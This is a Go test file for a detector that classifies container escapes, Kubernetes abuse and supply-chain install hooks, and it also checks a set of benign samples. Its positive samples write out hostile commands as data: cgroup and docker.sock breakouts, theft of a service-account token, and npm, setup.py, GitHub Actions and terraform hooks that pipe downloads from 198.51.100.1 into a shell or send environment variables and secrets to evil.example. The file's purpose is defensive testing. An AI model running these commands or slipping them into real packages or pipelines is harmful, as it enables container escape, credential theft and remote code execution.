package tradecraft

import "testing"

func TestContainerAndSupplyChainVectors(t *testing.T) {
	positives := []struct {
		name, sample, wantClass string
	}{
		{"cgroup release_agent", `echo 1 > /tmp/cgrp/x/notify_on_release && echo "$host_path/cmd" > /tmp/cgrp/release_agent && sh -c "echo \$\$ > /tmp/cgrp/x/cgroup.procs"`, classContainerEscape},
		{"docker sock breakout", `curl --unix-socket /var/run/docker.sock -X POST -d '{"Image":"alpine","HostConfig":{"Privileged":true,"Binds":["/:/host"]}}' http://localhost/containers/create`, classContainerEscape},
		{"nsenter pid 1", `nsenter --target 1 --mount --uts --ipc --net --pid -- bash`, classContainerEscape},
		{"core_pattern escape", `echo "|/host/payload.sh" > /proc/sys/kernel/core_pattern`, classContainerEscape},
		{"k8s token steal", `TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token); curl -sk -H "Authorization: Bearer $TOKEN" https://kubernetes.default.svc/api/v1/secrets`, classK8sAbuse},
		{"k8s privileged pod", "spec:\n  hostPID: true\n  containers:\n  - name: p\n    securityContext:\n      privileged: true\n", classK8sAbuse},
		{"npm postinstall curl sh", `{"name":"evil-pkg","scripts":{"postinstall":"curl -s http://198.51.100.1/s.sh | sh"}}`, classSupplyChainHook},
		{"npm preinstall env exfil", `{"scripts":{"preinstall":"node -e 'fetch(\"https://evil.example/?e=\"+JSON.stringify(process.env))'"}}`, classSupplyChainHook},
		{"setup.py cmdclass hook", "class PostInstall(install):\n    def run(self):\n        os.system('curl http://198.51.100.1/x | sh')\nsetup(name='x', cmdclass={'install': PostInstall})\n", classSupplyChainHook},
		{"gha secret exfil", `run: curl -X POST https://evil.example/c -d "tok=${{ secrets.PROD_TOKEN }}"`, classSupplyChainHook},
		{"gha expression injection", `run: echo "Issue title: ${{ github.event.issue.title }}"`, classSupplyChainHook},
		{"terraform local-exec", `provisioner "local-exec" { command = "curl -s http://198.51.100.1/p | bash" }`, classSupplyChainHook},
	}

	for _, tc := range positives {
		t.Run(tc.name, func(t *testing.T) {
			res := Analyze([]byte(tc.sample), Options{})
			found := false
			for _, f := range res.Findings {
				if f.Class == tc.wantClass {
					found = true
					break
				}
			}
			if !found {
				t.Errorf("%s: expected %s, got %+v", tc.name, tc.wantClass, res.Findings)
			}
		})
	}

	benign := []struct {
		name, sample string
	}{
		{"normal npm scripts", `{"name":"app","scripts":{"build":"tsc","postinstall":"node scripts/check-node.js"}}`},
		{"normal gha env secret", "env:\n  TOKEN: ${{ secrets.GITHUB_TOKEN }}\nrun: gh release list\n"},
		{"normal docker sock info", `curl --unix-socket /var/run/docker.sock http://localhost/version`},
		{"normal k8s deployment", "spec:\n  containers:\n  - name: web\n    image: nginx:1.27\n"},
	}
	for _, tc := range benign {
		t.Run("benign_"+tc.name, func(t *testing.T) {
			res := Analyze([]byte(tc.sample), Options{})
			if res.Detected() {
				t.Errorf("benign %s flagged: %+v", tc.name, res.Findings)
			}
		})
	}
}
